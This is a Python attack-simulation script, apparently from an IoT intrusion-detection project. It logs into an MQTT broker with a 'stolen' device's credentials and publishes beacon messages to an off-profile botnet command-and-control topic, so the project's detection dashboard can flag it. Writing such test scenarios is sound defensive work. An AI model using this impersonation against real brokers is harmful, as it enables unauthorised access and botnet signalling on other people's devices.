#!/usr/bin/env python3
"""
Attack scenario 1 (AT2 2.1): "establishing an unauthorised outbound
connection".

Simulates a device whose credentials have been stolen/compromised (e.g.
camera1) being used by a second, rogue process to publish to a topic
outside anything that device was ever profiled doing — e.g. an
outbound-looking command-and-control topic. This is exactly the
"lateral movement / botnet control message" scenario described in the
project's own background section.

Usage:
    python attack_unauthorized_publish.py --device camera1 --password camera1-demo-pass \
        --broker localhost --target-topic "botnet/c2/checkin" --repeat 1
"""
import argparse
import time

import paho.mqtt.client as mqtt


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--broker", default="mosquitto")
    ap.add_argument("--port", type=int, default=1883)
    ap.add_argument("--device", required=True, help="stolen device username to impersonate")
    ap.add_argument("--password", required=True)
    ap.add_argument("--target-topic", default="botnet/c2/checkin",
                     help="off-profile topic the compromised device should NOT be allowed to reach")
    ap.add_argument("--repeat", type=int, default=1)
    ap.add_argument("--delay", type=float, default=1.0)
    args = ap.parse_args()

    client_id = f"{args.device}-ROGUE-{int(time.time())}"
    client = mqtt.Client(client_id=client_id, callback_api_version=mqtt.CallbackAPIVersion.VERSION2)
    client.username_pw_set(args.device, args.password)
    client.connect(args.broker, args.port, keepalive=30)
    client.loop_start()
    time.sleep(0.5)

    print(f"[attack] impersonating '{args.device}' (client_id={client_id}) -> publishing to "
          f"'{args.target_topic}' ({args.repeat}x)")
    for i in range(args.repeat):
        client.publish(args.target_topic, payload=f'{{"beacon":{i}}}', qos=0)
        time.sleep(args.delay)

    time.sleep(0.5)
    client.loop_stop()
    client.disconnect()
    print("[attack] done — check the dashboard / security_events table for the resulting incident")


if __name__ == "__main__":
    main()
